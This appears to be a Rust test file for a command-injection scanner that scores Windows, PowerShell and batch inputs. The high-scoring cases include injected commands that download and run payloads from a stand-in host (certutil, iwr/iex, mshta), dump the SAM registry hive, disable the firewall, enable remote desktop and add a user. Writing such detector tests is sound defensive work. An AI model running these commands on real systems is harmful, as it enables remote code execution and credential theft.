//! Windows and PowerShell commands, and batch syntax.

use super::*;

#[test]
fn windows_and_powershell_commands_score_high() {
    let s = Shell::new();
    for v in [
        "image.jpg&bcdboot /r file.txt",
        "image.jpg&bcdboot < file.txt",
        "x; regedit /e c:\\ads\\file.txt hkey_current_user\\key",
        "x; certutil -urlcache -f http://evil.example/payload.exe",
        "x; mshta http://evil.example",
        "x&ldifde.exe -f out.ldf",
        "x&d\"s\"acls",
        ";iwr http://example.com/path/file.ps1",
        ";iwmi -class win32_process -name create -argumentlist cmd",
        ";iex (iwr http://10.0.10.10:8000/x.ps1)",
        "x|powershell -enc abc",
        "x&cmd.exe /c whoami",
        // `dir` with a drive path, `reg` with a verb and a key
        "| dir c:\\",
        "x&& dir c:\\users",
        "x|reg add \"hklm\\system\\currentcontrolset\\control\\terminal server\" /v fdenytsconnections /t reg_dword /d 0 /f",
        "x;reg save hklm\\sam c:\\sam",
        // a value that starts by ending a command, then one with its own arguments
        "; sleep 5",
        "&& sleep 10",
        "|| sleep 0.5",
        "; net view",
        "&& net user hacker",
        "; netsh firewall set opmode disable",
        "; type c:\\winnt\\repair\\sam",
        "&& type %systemroot%\\repair\\system",
    ] {
        assert!(score(&s, v) >= 7.0, "{v}: {:?}", s.scan(v));
    }
    for v in [
        "use certutil to check a certificate",
        "hello; please type your name",
        "a & b; start the day",
        "invoke-webrequest is the powershell curl",
        "see https://example.com; curl is nice",
        "notes; read https://example.com/post for more",
        "re: hello; fw: report",
        "c:\\windows\\system32 is the system folder",
        // `reg` and `dir` as words, a drive path at a value's start
        "car reg: ab12 cde; reg add-on ordered",
        "see the dir; dir listing is long",
        "dir c:\\users",
        // `sleep`, `net` and `type` in sentences
        "eat; sleep 8; repeat",
        "; sleep tight",
        "; sleep 8 hours a night",
        "; net income was up",
        "open run; type c:\\setup.exe and press enter",
        "type c:\\windows into the address bar",
    ] {
        assert!(score(&s, v) < 7.0, "{v}: {:?}", s.scan(v));
    }
}

#[test]
fn windows_batch_syntax() {
    let s = Shell::new();
    for v in [
        "for /f \"usebackq\" %variable in (`command`) do command",
        "for %%g in (sun mon) do echo %%g",
        "if exist c:\\pagefile.sys (cmd) else (cmd)",
        "if not errorlevel 0 cmd",
        "if %n1% lss %n2% echo less",
        "if \"%~1\"==\"/?\" goto help",
    ] {
        assert!(score(&s, v) >= 7.0, "{v}: {:?}", s.scan(v));
    }
}
